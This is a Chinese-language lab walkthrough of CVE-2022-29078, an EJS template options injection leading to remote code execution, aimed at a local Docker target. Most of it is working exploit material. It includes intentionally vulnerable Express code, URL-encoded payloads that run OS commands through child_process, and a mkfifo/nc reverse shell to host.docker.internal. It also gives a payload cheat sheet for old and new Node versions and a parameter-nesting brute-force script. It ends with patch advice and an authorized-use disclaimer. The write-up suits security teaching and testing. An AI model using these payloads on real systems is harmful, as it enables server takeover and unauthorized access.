# 🔥 CVE-2022-29078 — EJS Options Injection → RCE

> **TL;DR**：`/user` 端點把使用者可控的 `req.query.settings` 直接當成 EJS 的 `options` 傳進 `renderFile`，攻擊者透過 `outputFunctionName` 把任意 JavaScript 注入 EJS 編譯出來的函式，進而在伺服器上執行 OS 指令（RCE）。

| 項目 | 內容 |
|------|------|
| 漏洞編號 | CVE-2022-29078 |
| 類型 | Server-Side Template Injection → RCE |
| 影響套件 | `ejs` ≤ 3.1.6（本靶機鎖 `3.1.6`） |
| 修補版本 | `ejs` ≥ 3.1.7 |
| 注入點 | `GET /user?id=1&settings[outputFunctionName]=…` |
| 執行時機 | EJS 模板**編譯階段**（輸出走 server stdout，非 HTTP 回應） |

## 目錄
1. [漏洞背景](#1-漏洞背景)
2. [本靶機漏洞點](#2-本靶機漏洞點)
3. [原理：為什麼能注入](#3-原理為什麼-outputfunctionname-能注入)
4. [驗證漏洞](#4-驗證漏洞任意-js-執行)
5. [OS 指令執行（RCE）](#5-os-指令執行rce)
6. [Reverse Shell](#6-reverse-shell)
7. [Payload 速查表（新舊 Node 相容）](#7-payload-速查表新舊-node-相容)
8. [黑箱測試技巧](#8-黑箱測試技巧)
9. [修補建議](#9-修補建議)
10. [Appendix：req.query 巢狀解析](#10-appendix--reqquery-巢狀解析)

---

## 1. 漏洞背景

EJS（Embedded JavaScript Templates）是 Node.js 常用的模板引擎，呼叫方式：

```js
ejs.renderFile(path, data, options)
```

第三個參數 `options` 會進入 EJS「產生輸出函式」的邏輯，其中有一個選項 **`outputFunctionName`**，用來指定輸出 HTML 時所用的函式名稱。

> ⚠️ 若攻擊者能控制 `outputFunctionName`，EJS 會把它 **原封不動嵌入它所編譯的 JavaScript**，形成 RCE。

---

## 2. 本靶機漏洞點

`app.js` 的 `/user` 端點：

```js
app.get('/user', (req, res) => {
  const id = req.query.id || '1';
  const user = users[id] || users[1];

  // 💣 不安全：直接把 query.settings 當成 EJS options
  const options = req.query.settings || {};

  ejs.renderFile('views/user.ejs', { user }, options, (err, html) => {
    res.send(html);
  });
});
```

漏洞成立的四個條件：

| 條件 | 說明 |
|------|------|
| 使用者可控 | `settings[...]` 來自 query string |
| 傳入 EJS | `options` 直接丟給 `renderFile` |
| 漏洞版本 | `ejs 3.1.6` 含 `outputFunctionName` 注入 |
| 有輸出標籤 | `user.ejs` 內有 `<%= user.name %>` 會觸發 |

---

## 3. 原理：為什麼 `outputFunctionName` 能注入

### 3.1 EJS 會把模板「編譯成 JavaScript 函式」

模板：

```ejs
<p>Hi, <%= user.name %></p>
```

EJS 不是逐行 render，而是先把整份模板轉成一個 JS 函式再執行，類似：

```js
function anonymous(data) {
  var __output = "";
  __append("<p>Hi, ");
  __append(user.name);
  __append("</p>");
  return __output;
}
```

`<%= ... %>` 的內容會被塞進 `__append()`，而這個 append 函式的名字，正是由 **`outputFunctionName`** 決定（預設 `__append` / `_append`）。

### 3.2 注入 `outputFunctionName` → 編譯期執行任意 JS

當攻擊者傳入：

```
settings[outputFunctionName]=x;console.log(123);s
```

EJS 編譯出的函式變成：

```js
function anonymous(data) {
  var x;console.log(123);s = "";
  x;console.log(123);s("<p>Hi, ");
  x;console.log(123);s(user.name);
  x;console.log(123);s("</p>");
}
```

注意第一行 `var x;console.log(123);s = "";`——**在模板編譯當下就執行了 `console.log(123)`**。

> ✅ 只要模板裡至少有一個 `<%=`，`outputFunctionName` 注入即成立。

---

## 4. 驗證漏洞（任意 JS 執行）

貼進網址列：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x;console.log("HACKED");s
```

回去看跑 docker 的終端機，會印出 `HACKED` → `outputFunctionName` 已被覆蓋，可執行任意 JS。

> 💡 網頁本身可能顯示 500 / 壞頁，這是正常的——注入的輸出走 **server / 容器 stdout**，不是 HTTP 回應。

---

## 5. OS 指令執行（RCE）

Node 可透過內建模組取得 `child_process`。最經典（舊版 Node）：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x;global.process.mainModule.require("child_process").exec("id");s
```

想**直接在終端機看到 `id` 輸出**（通用版，新舊 Node 都可）：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x%3Bconsole.log%28%28global.process.mainModule%3Fglobal.process.mainModule.require%28%27child_process%27%29%3Aglobal.process.getBuiltinModule%28%27child_process%27%29%29.execSync%28%27id%27%29.toString%28%29%29%3Bs
```

容器內是 root，會看到：

```
uid=0(root) gid=0(root) groups=0(root)
```

---

## 6. Reverse Shell

在攻擊端開 listener：

```bash
nc -lvnp 1337
```

> 容器要打回本機 host 時，位址用 `host.docker.internal`。

反彈 shell 的明碼指令：

```bash
mkfifo /tmp/f; /bin/sh -i < /tmp/f 2>&1 | nc host.docker.internal 1337 > /tmp/f
```

可直接貼網址列的完整 payload 見 [§7 ④](#-通用版--reverse-shell)。

**完整攻擊鏈：**

```
URL query → EJS options injection → outputFunctionName 注入
          → 編譯期 eval JS → child_process → OS Command → Reverse Shell
```

---

## 7. Payload 速查表（新舊 Node 相容）

> `process.mainModule` 自 Node 14 起 deprecated、**Node 20+ 預設為 `undefined`**。
> 本靶機 `Dockerfile` 鎖 `node:18-alpine`，舊版 payload 可直接用；若改用新版 Node 測試，
> 需改用 `process.getBuiltinModule()`（Node 22.3+）。建議平時收錄「通用 fallback」版。

| # | 適用環境 | 取得 `child_process` 的方式 |
|---|----------|------------------------------|
| ① | Node ≤ 18（本靶機） | `global.process.mainModule.require('child_process')` |
| ② | Node ≥ 20 / 22 | `global.process.getBuiltinModule('child_process')` |
| ③ ④ | 通用 fallback | `mainModule ? mainModule.require(…) : getBuiltinModule(…)` |

### ① 舊版 Node（本靶機預設環境）
```
?id=1&settings[outputFunctionName]=x;global.process.mainModule.require('child_process').execSync('id');s
```

### ② 新版 Node（≥ 20 / 22）
```
?id=1&settings[outputFunctionName]=x;global.process.getBuiltinModule('child_process').execSync('id');s
```

### ③ 通用版 — 寫檔驗證（新舊自動 fallback）

明碼：
```
x;(global.process.mainModule?global.process.mainModule.require('child_process'):global.process.getBuiltinModule('child_process')).execSync('id > /tmp/pwned 2>&1');s
```

URL-encoded（貼網址列，寫到 `/tmp/pwned`）：
```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x%3B%28global.process.mainModule%3Fglobal.process.mainModule.require%28%27child_process%27%29%3Aglobal.process.getBuiltinModule%28%27child_process%27%29%29.execSync%28%27id%20%3E%20/tmp/pwned%202%3E%261%27%29%3Bs
```

驗證：
```bash
docker exec $(docker ps -qf ancestor=ejs-cve) cat /tmp/pwned   # 看到 uid=... 即 RCE 成立
```

### ④ 通用版 — Reverse Shell

明碼：
```
x;(global.process.mainModule?global.process.mainModule.require('child_process'):global.process.getBuiltinModule('child_process')).exec("mkfifo /tmp/f; /bin/sh -i < /tmp/f 2>&1 | nc host.docker.internal 1337 > /tmp/f");s
```

URL-encoded：
```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x%3B%28global.process.mainModule%3Fglobal.process.mainModule.require%28%27child_process%27%29%3Aglobal.process.getBuiltinModule%28%27child_process%27%29%29.exec%28%22mkfifo%20/tmp/f%3B%20/bin/sh%20-i%20%3C%20/tmp/f%202%3E%261%20%7C%20nc%20host.docker.internal%201337%20%3E%20/tmp/f%22%29%3Bs
```

> 註：注入的程式碼在 EJS 模板**編譯階段**執行，輸出走 server / 容器 stdout；HTTP 回應通常是 500 或壞頁，屬正常現象，RCE 已經發生。

---

## 8. 黑箱測試技巧

黑箱看不到源碼時，要猜後端把你的參數放進哪一層巢狀結構。

### Step 1 — 測試能否控制 options
```
?settings[outputFunctionName]=x;console.log('TEST');s
```
server console 有動靜 → 命中。

### Step 2 — 多層巢狀 brute-force
```
?settings[view options][outputFunctionName]=…
?options[outputFunctionName]=…
?config[options][outputFunctionName]=…
?ejs[outputFunctionName]=…
?foo[bar][outputFunctionName]=…
```

### Step 3 — 用錯誤訊息反推
options 不合法時 EJS 會丟編譯錯誤，訊息常包含你控制的 key：
```
TypeError: x;console.log('TEST');s is not a function
```
→ 代表你的值已被當成 `outputFunctionName` 使用。

### Step 4 — 自動化枚舉
```python
keys = ["settings", "options", "view options", "render", "config", "ejs", "foo", "bar"]
for a in keys:
    for b in keys:
        url = f"/user?{a}[{b}][outputFunctionName]=x;console.log('TEST');s"
        # send request，觀察 server console / 錯誤訊息
```

---

## 9. 修補建議

| # | 修補 |
|---|------|
| 1 | **絕不**把使用者輸入直接當成 EJS options |
| 2 | options 用白名單 / 固定物件，必要時 `{ strict: true }` |
| 3 | 升級 `ejs` ≥ 3.1.7（本 CVE 修補版） |
| 4 | 不要在流程中使用或透傳 `outputFunctionName` |
| 5 | 不信任 query string，對 `req.query` 做型別與結構驗證 |

---

## 10. Appendix — `req.query` 巢狀解析

`query.settings` 其實是 **Express 把 query string 解析成物件**的結果。

```
/user?id=1&role=admin
```
```js
req.query = { id: "1", role: "admin" }
```

用中括號就能產生**巢狀物件**：

```
/user?id=1&settings[color]=red&settings[size]=L
```
```js
req.query = { id: "1", settings: { color: "red", size: "L" } }
```

所以 `settings` 不是保留字，只是中括號語法產生的巢狀物件。於是：

```
/user?id=1&settings[outputFunctionName]=evilJS
```
```js
options.outputFunctionName = "evilJS"   // → EJS 編譯時 eval → RCE
```

---

> ⚖️ 本實驗僅供授權的資安教學與研究使用，請勿對未授權系統進行測試。
